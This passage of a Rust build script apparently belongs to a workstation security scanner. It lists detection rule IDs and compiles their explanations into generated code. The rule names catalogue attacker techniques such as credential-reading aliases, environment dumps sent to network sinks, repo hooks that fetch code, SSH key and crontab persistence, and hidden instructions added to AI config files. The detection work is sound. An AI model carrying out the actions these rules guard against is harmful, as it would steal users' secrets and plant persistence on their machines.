        "sudo_recursive_perms_broad_path",
        "SudoRecursivePermsBroadPath",
    ),
    // Container-runtime rules (M8 ch5).
    ("docker_run_privileged", "DockerRunPrivileged"),
    (
        "docker_run_sensitive_bind_mount",
        "DockerRunSensitiveBindMount",
    ),
    ("docker_exec_prod_container", "DockerExecProdContainer"),
    // Workstation hygiene rules (M9 ch1).
    (
        "hygiene_private_key_loose_perms",
        "HygienePrivateKeyLoosePerms",
    ),
    ("hygiene_env_world_readable", "HygieneEnvWorldReadable"),
    (
        "hygiene_kubeconfig_group_readable",
        "HygieneKubeconfigGroupReadable",
    ),
    (
        "hygiene_npmrc_plaintext_token",
        "HygieneNpmrcPlaintextToken",
    ),
    (
        "hygiene_pypirc_plaintext_token",
        "HygienePypircPlaintextToken",
    ),
    (
        "hygiene_ssh_config_unsafe_include",
        "HygieneSshConfigUnsafeInclude",
    ),
    (
        "hygiene_git_credential_helper_store",
        "HygieneGitCredentialHelperStore",
    ),
    (
        "hygiene_shell_history_secret_like",
        "HygieneShellHistorySecretLike",
    ),
    ("hygiene_cloud_creds_bad_perms", "HygieneCloudCredsBadPerms"),
    ("hygiene_db_dump_in_repo", "HygieneDbDumpInRepo"),
    // Persistence-mechanism state-change rules (M9 ch2).
    (
        "persistence_shell_rc_modified",
        "PersistenceShellRcModified",
    ),
    (
        "persistence_authorized_keys_new_entry",
        "PersistenceAuthorizedKeysNewEntry",
    ),
    ("persistence_crontab_modified", "PersistenceCrontabModified"),
    (
        "persistence_launch_agent_added",
        "PersistenceLaunchAgentAdded",
    ),
    (
        "persistence_ssh_config_include",
        "PersistenceSshConfigInclude",
    ),
    ("persistence_direnv_new_envrc", "PersistenceDirenvNewEnvrc"),
    // Shell-alias / function risk rules (M9 ch3).
    (
        "alias_overrides_critical_command",
        "AliasOverridesCriticalCommand",
    ),
    ("alias_contains_network_call", "AliasContainsNetworkCall"),
    (
        "alias_contains_credential_read",
        "AliasContainsCredentialRead",
    ),
    ("alias_recently_added", "AliasRecentlyAdded"),
    // Environment-variable lifecycle rules (M9 ch4).
    (
        "env_sensitive_exposed_to_unknown_script",
        "EnvSensitiveExposedToUnknownScript",
    ),
    (
        "env_sensitive_persisted_in_shell_rc",
        "EnvSensitivePersistedInShellRc",
    ),
    ("env_printenv_to_network_sink", "EnvPrintenvToNetworkSink"),
    // Executable-provenance + PATH-shadowing rules (M9 ch5).
    ("exec_in_tmp", "ExecInTmp"),
    ("exec_recently_modified", "ExecRecentlyModified"),
    ("exec_world_writable", "ExecWorldWritable"),
    ("exec_shadows_system_command", "ExecShadowsSystemCommand"),
    ("exec_unsigned", "ExecUnsigned"),
    ("exec_in_repo_bin", "ExecInRepoBin"),
    (
        "path_writable_dir_before_system",
        "PathWritableDirBeforeSystem",
    ),
    ("path_duplicate_command_name", "PathDuplicateCommandName"),
    ("path_dir_in_repo", "PathDirInRepo"),
    ("path_dir_in_tmp", "PathDirInTmp"),
    // Repo-hook / automation guard rules (M9 ch6).
    ("repo_hook_network_call", "RepoHookNetworkCall"),
    ("repo_hook_credential_read", "RepoHookCredentialRead"),
    ("repo_hook_sudo", "RepoHookSudo"),
    (
        "repo_hook_suspicious_shell_pattern",
        "RepoHookSuspiciousShellPattern",
    ),
    ("repo_hook_external_fetch", "RepoHookExternalFetch"),
    // Blast-radius rules (M10 ch1).
    ("blast_deletes_outside_repo", "BlastDeletesOutsideRepo"),
    ("blast_writes_system_path", "BlastWritesSystemPath"),
    ("blast_symlink_traversal", "BlastSymlinkTraversal"),
    ("blast_empty_var_glob", "BlastEmptyVarGlob"),
    ("blast_find_delete", "BlastFindDelete"),
    ("blast_rsync_delete", "BlastRsyncDelete"),
    ("blast_large_file_count", "BlastLargeFileCount"),
    // Post-run diff rule (M10 ch2).
    ("post_run_shell_rc_modified", "PostRunShellRcModified"),
    // Tainted-content tracking rules (M10 ch3).
    ("exec_of_tainted_file", "ExecOfTaintedFile"),
    (
        "command_sourced_from_tainted_file",
        "CommandSourcedFromTaintedFile",
    ),
    // Anomaly-detection rules (M10 ch5, D2).
    (
        "anomaly_first_time_in_this_repo",
        "AnomalyFirstTimeInThisRepo",
    ),
    ("anomaly_rare_in_baseline", "AnomalyRareInBaseline"),
    // Command-card rules (M11 ch1).
    ("command_card_verified", "CommandCardVerified"),
    ("command_card_unverified", "CommandCardUnverified"),
    ("command_card_mismatch", "CommandCardMismatch"),
    // Repo command-manifest rules (M11 ch2).
    ("repo_command_unknown", "RepoCommandUnknown"),
    (
        "repo_command_dangerous_pattern",
        "RepoCommandDangerousPattern",
    ),
    // Honeytoken / canary rule (M11 ch3, D3).
    ("canary_token_touched", "CanaryTokenTouched"),
    // Paste-provenance rule (M12 ch1). Companion-file state + content-hash match;
    // no PATTERN_TABLE entry (the trigger is not a regex), category "clipboard".
    ("paste_source_mismatch", "PasteSourceMismatch"),
    // AI-config drift rules (M13 ch5). Diff-triggered by `tirith ai diff`; no
    // PATTERN_TABLE entry (the trigger is a snapshot diff), category "aifile".
    (
        "ai_config_hidden_instruction_added",
        "AiConfigHiddenInstructionAdded",
    ),
    ("ai_config_tool_use_escalation", "AiConfigToolUseEscalation"),
    // Cross-event correlation rules (W7). Session/post-process, fired by
    // `correlate_session` over a bounded per-session event ring; no PATTERN_TABLE
    // entry (the trigger is a sequence, not a single input). Category "correlation".
    ("secret_write_then_network", "SecretWriteThenNetwork"),
    (
        "dependency_change_then_network",
        "DependencyChangeThenNetwork",
    ),
    ("delete_then_force_push", "DeleteThenForcePush"),
    ("mass_file_deletion", "MassFileDeletion"),
    // A2 — scan coverage incompleteness (assembled by the scan driver).
    ("analysis_incomplete", "AnalysisIncomplete"),
    // B5 installed-distribution integrity (correlated by the installed-tree scan).
    (
        "python_installed_integrity_violation",
        "PythonInstalledIntegrityViolation",
    ),
    // B6 Python startup-hook execution (correlated by the installed-tree scan).
    (
        "python_startup_hook_suspicious",
        "PythonStartupHookSuspicious",
    ),
    (
        "python_startup_hook_cross_runtime",
        "PythonStartupHookCrossRuntime",
    ),
    // B7 native import-execution chain (correlated by native triage over an
    // archive member or installed native module).
    (
        "native_import_execution_chain",
        "NativeImportExecutionChain",
    ),
    // B8 + DB-D artifact/member known-malicious hash match (feature-gated,
    // externally triggered; unreachable until the hash-lookup feature + DB land).
    ("artifact_known_malicious", "ArtifactKnownMalicious"),
    // B8 wheel structurally rejected by the hardened reader (path traversal, encrypted
    // member, CRC mismatch, duplicate-path collision); synthesized by `package inspect`.
    ("wheel_structurally_rejected", "WheelStructurallyRejected"),
    // D3 package-firewall download-vs-expected hash mismatch. Its only emitter
    // (the quarantine re-hash in the removed pip firewall) is gone; the rule id
    // stays so policies and audit readers that name it keep parsing. No fixture.
    (
        "artifact_download_integrity_mismatch",
        "ArtifactDownloadIntegrityMismatch",
    ),
    // F2 package-firewall release differential anomaly (externally triggered by
    // `artifact::release_diff` comparing two on-disk wheels; no fixture).
    ("artifact_release_anomaly", "ArtifactReleaseAnomaly"),
];

const VALID_CATEGORIES: &[&str] = &[
    "hostname",
    "path",
    "transport",
    "terminal",
    "command",
    "code",
    "environment",
    "network",
    "config",
    "ecosystem",
    "rendered",
    "cloaking",
    "clipboard",
    "pdf",
    "credential",
    "policy",
    "custom",
    "license",
    "threatintel",
    "output",
    "context",
    "hygiene",
    "persistence",
    "aliases",
    "exec",
    "hooks",
    "blast",
    "taint",
    "anomaly",
    "command_card",
    "commands_manifest",
    "canary",
    // M13 ch5 — AI-config drift rules, emitted by `tirith ai diff`.
    "aifile",
    // W7: cross-event correlation rules, emitted by `correlate_session`.
    "correlation",
    // A2: scan-coverage rules, assembled by the scan driver from coverage gaps.
    "scan",
];

#[derive(Deserialize)]
struct RuleExplanationsFile {
    rule: Vec<RuleExplanationEntry>,
}

#[derive(Deserialize)]
struct RuleExplanationEntry {
    id: String,
    title: String,
    category: String,
    severity_rationale: String,
    description: String,
    #[serde(default)]
    examples_bad: Vec<String>,
    #[serde(default)]
    examples_good: Vec<String>,
    false_positive_guidance: String,
    remediation: String,
    mitre_id: Option<String>,
    #[serde(default)]
    references: Vec<String>,
}

fn compile_rule_explanations(data_dir: &Path, out_dir: &str) {
    let path = data_dir.join("rule_explanations.toml");
    let content = fs::read_to_string(&path)
        .unwrap_or_else(|e| panic!("Failed to read rule_explanations.toml: {e}"));
    let file: RuleExplanationsFile = toml::from_str(&content)
        .unwrap_or_else(|e| panic!("Failed to parse rule_explanations.toml: {e}"));

    let expected: std::collections::HashMap<&str, &str> = EXPECTED_RULES.iter().copied().collect();

    let mut seen: std::collections::HashSet<String> = std::collections::HashSet::new();
    for entry in &file.rule {
        if !seen.insert(entry.id.clone()) {
            panic!("rule_explanations.toml: duplicate id '{}'", entry.id);
        }
    }

    for entry in &file.rule {
        if !expected.contains_key(entry.id.as_str()) {
            panic!(
                "rule_explanations.toml: unknown id '{}' — not a RuleId variant",
                entry.id
            );
        }
    }

    for (snake, _pascal) in EXPECTED_RULES {
        if !seen.contains(*snake) {
            panic!("rule_explanations.toml: missing entry for '{snake}'");
        }
    }

    for entry in &file.rule {
        if !VALID_CATEGORIES.contains(&entry.category.as_str()) {
            panic!(
                "rule_explanations.toml: invalid category '{}' for rule '{}' — \
                 valid: {:?}",
                entry.category, entry.id, VALID_CATEGORIES
            );
        }
    }

    let esc = |s: &str| esc_rust_str(s);

    let mut code = String::new();
    code.push_str(
        "// Auto-generated from rule_explanations.toml — DO NOT EDIT.\n\
         // Modify assets/data/rule_explanations.toml and rebuild.\n\n",
    );

    for entry in &file.rule {
        let upper_id = entry.id.to_uppercase();
        if !entry.examples_bad.is_empty() {
            code.push_str(&format!(
                "static RULE_{upper_id}_EXAMPLES_BAD: &[&str] = &[\n"
            ));
            for ex in &entry.examples_bad {
                code.push_str(&format!("    \"{}\",\n", esc(ex)));
            }
            code.push_str("];\n");
        }
        if !entry.examples_good.is_empty() {
            code.push_str(&format!(
                "static RULE_{upper_id}_EXAMPLES_GOOD: &[&str] = &[\n"
            ));
            for ex in &entry.examples_good {
                code.push_str(&format!("    \"{}\",\n", esc(ex)));
            }
            code.push_str("];\n");
        }
        if !entry.references.is_empty() {
            code.push_str(&format!(
                "static RULE_{upper_id}_REFERENCES: &[&str] = &[\n"
            ));
            for r in &entry.references {
                code.push_str(&format!("    \"{}\",\n", esc(r)));
            }
            code.push_str("];\n");
        }
    }

    code.push_str("\npub const RULE_EXPLANATIONS: &[RuleExplanation] = &[\n");
    for entry in &file.rule {
        let upper_id = entry.id.to_uppercase();
        let mitre = match &entry.mitre_id {
            Some(id) => format!("Some(\"{}\")", esc(id)),
            None => "None".to_string(),
        };
        let bad = if entry.examples_bad.is_empty() {
            "&[]".to_string()
        } else {
            format!("RULE_{upper_id}_EXAMPLES_BAD")
        };
        let good = if entry.examples_good.is_empty() {
            "&[]".to_string()
        } else {
            format!("RULE_{upper_id}_EXAMPLES_GOOD")
        };
        let refs = if entry.references.is_empty() {
            "&[]".to_string()
        } else {
            format!("RULE_{upper_id}_REFERENCES")
        };
        code.push_str(&format!(
            "    RuleExplanation {{\n\
             \x20       id: \"{}\",\n\
             \x20       title: \"{}\",\n\
             \x20       category: \"{}\",\n\
             \x20       severity_rationale: \"{}\",\n\
             \x20       description: \"{}\",\n\
             \x20       examples_bad: {bad},\n\
             \x20       examples_good: {good},\n\
             \x20       false_positive_guidance: \"{}\",\n\
             \x20       remediation: \"{}\",\n\
             \x20       mitre_id: {mitre},\n\
             \x20       references: {refs},\n\
             \x20   }},\n",
            esc(&entry.id),
            esc(&entry.title),
            esc(&entry.category),
            esc(&entry.severity_rationale),
            esc(&entry.description),
            esc(&entry.false_positive_guidance),
            esc(&entry.remediation),
        ));
    }
    code.push_str("];\n");

    code.push_str(
        "\n/// MITRE ATT&CK lookup generated from rule_explanations.toml.\n\
         /// Single source of truth — replaces the hand-written match in engine.rs.\n\
         pub fn mitre_id_for_rule(rule_id: crate::verdict::RuleId) -> Option<&'static str> {\n\
         \x20   use crate::verdict::RuleId;\n\
         \x20   match rule_id {\n",
    );
    for entry in &file.rule {
        if let Some(mitre) = &entry.mitre_id {
            let pascal = expected
                .get(entry.id.as_str())
                .unwrap_or_else(|| panic!("no PascalCase for '{}'", entry.id));
            code.push_str(&format!(
                "        RuleId::{pascal} => Some(\"{}\"),\n",
                esc(mitre)
            ));
        }
    }
    code.push_str("        _ => None,\n    }\n}\n");

    // Per-rule remediation lookup. Exhaustive (build.rs panics above if any TOML
    // entry is missing), so the generated match needs no wildcard arm.
    code.push_str(
        "\n/// Per-rule remediation lookup generated from rule_explanations.toml.\n\
         ///\n\
         /// Returns the canonical \"what to do instead / how to make this safe\"\n\
         /// string for a `RuleId`. Exhaustive over every variant. Some rules have\n\
         /// no mechanical fix — their remediation is honest guidance rather than a\n\
         /// rewrite. An empty string means no remediation advice is available.\n\
         pub fn remediation_for_rule(rule_id: crate::verdict::RuleId) -> &'static str {\n\
         \x20   use crate::verdict::RuleId;\n\
         \x20   match rule_id {\n",
    );
    for entry in &file.rule {
        let pascal = expected
            .get(entry.id.as_str())
            .unwrap_or_else(|| panic!("no PascalCase for '{}'", entry.id));
        code.push_str(&format!(
            "        RuleId::{pascal} => \"{}\",\n",
            esc(&entry.remediation)
        ));
    }
    code.push_str("    }\n}\n");

    let out_path = Path::new(out_dir).join("rule_explanations_gen.rs");
    fs::write(&out_path, code).unwrap();
}
